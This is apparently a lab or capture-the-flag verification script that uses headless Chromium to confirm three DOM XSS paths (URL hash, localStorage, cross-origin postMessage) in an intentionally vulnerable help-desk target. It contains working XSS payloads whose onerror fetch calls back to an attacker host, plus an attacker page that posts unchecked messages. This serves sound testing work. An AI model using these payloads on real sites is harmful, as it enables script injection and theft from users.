#!/usr/bin/env python3
"""Real-browser verification of the three DOM source -> sink paths.

Runs in the attacker container with its own headless Chromium (this is the
player's browser, not the target's admin bot):
  1. location.hash  -> search heading innerHTML   (also via hashchange)
  2. localStorage   -> recent-searches innerHTML  (persisted, fires on load)
  3. postMessage    -> embed-card innerHTML       (cross-origin iframe,
     no origin check, exactly like the PortSwigger web-messages lab)
Each payload calls back to this process with a distinct marker. No Flag is
involved here; the Flag path itself is proven by browser_proof.py through
the target-local administrator browser.
"""
import asyncio
import http.server
import json
import os
import threading
import urllib.parse

from pyppeteer import launch

BASE = os.environ.get("TARGET_URL", "http://dom-xss-target:8080").rstrip("/")
CALLBACK_HOST = os.environ.get("CALLBACK_HOST", "attacker")
CALLBACK_PORT = int(os.environ.get("CALLBACK_PORT", "9091"))
CHROMIUM = os.environ.get("CHROMIUM_PATH", "/usr/bin/chromium-headless-shell")

hits = {name: threading.Event() for name in ("hash", "hashchange", "storage", "postmessage")}


class Callback(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        marker = urllib.parse.parse_qs(parsed.query).get("m", [None])[0]
        if parsed.path == "/hit" and marker in hits:
            hits[marker].set()
        if parsed.path == "/attacker.html":
            # Attacker page on this process's own origin: embeds the target
            # card cross-origin and posts a message with no origin
            # relationship, mirroring the public PortSwigger web-messages
            # writeups. (Navigating to the 204 /hit endpoint aborts in
            # Chromium, so the attacker page is served as real HTML.)
            message = json.dumps({
                "type": "helpdesk-card",
                "title": payload("postmessage"),
                "summary": "x",
                "url": "/articles",
            })
            body = (
                "<!DOCTYPE html><html><body>"
                f"<iframe id=\"card\" src=\"{BASE}/embed/card.html\"></iframe>"
                "<script>"
                "document.getElementById('card').addEventListener('load', function () {"
                f"this.contentWindow.postMessage({message}, '*');"
                "});"
                "</script></body></html>").encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()

    def log_message(self, *_):
        pass


def payload(marker):
    cb = f"http://{CALLBACK_HOST}:{CALLBACK_PORT}/hit?m={marker}"
    return f"<img src=x onerror=\"fetch('{cb}')\">"


async def main():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Callback)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    browser = await launch(
        executablePath=CHROMIUM, headless=True, autoClose=False,
        args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu",
              "--disable-background-networking", "--disable-extensions",
              "--no-first-run"],
        handleSIGINT=False, handleSIGTERM=False, handleSIGHUP=False)
    try:
        page = await browser.newPage()
        page.setDefaultNavigationTimeout(20000)

        print("[1/4] location.hash -> innerHTML on search page load")
        await page.goto(BASE + "/search#q=" + urllib.parse.quote(payload("hash"), safe=""),
                        waitUntil="domcontentloaded")
        assert hits["hash"].wait(15), "hash DOM XSS did not execute"

        print("[2/4] hashchange -> innerHTML without reload")
        await page.goto(BASE + "/search", waitUntil="domcontentloaded")
        await page.evaluate(
            "(h) => { location.hash = 'q=' + encodeURIComponent(h); }",
            payload("hashchange"))
        assert hits["hashchange"].wait(15), "hashchange DOM XSS did not execute"

        print("[3/4] localStorage recent searches -> innerHTML on next load")
        # The hash searches above were remembered in localStorage; a fresh
        # visit to the home page renders them through the storage sink.
        await page.goto(BASE + "/", waitUntil="domcontentloaded")
        await asyncio.sleep(2)
        # Directly seed a distinct storage payload as well, then reload.
        await page.evaluate(
            "(p) => localStorage.setItem('qiyun_recent_searches', JSON.stringify([p]))",
            payload("storage"))
        await page.goto(BASE + "/", waitUntil="domcontentloaded")
        assert hits["storage"].wait(15), "localStorage DOM XSS did not execute"

        print("[4/4] cross-origin postMessage -> embed card innerHTML")
        # Attacker page on this container's origin embeds the target card
        # and posts a message with no origin relationship, mirroring the
        # public PortSwigger web-messages writeups.
        await page.goto(f"http://{CALLBACK_HOST}:{CALLBACK_PORT}/attacker.html",
                        waitUntil="domcontentloaded")
        assert hits["postmessage"].wait(15), "postMessage DOM XSS did not execute"
    finally:
        await browser.close()
        server.shutdown()
    print("PASS: hash, hashchange, localStorage and postMessage DOM paths all executed")


if __name__ == "__main__":
    asyncio.run(main())
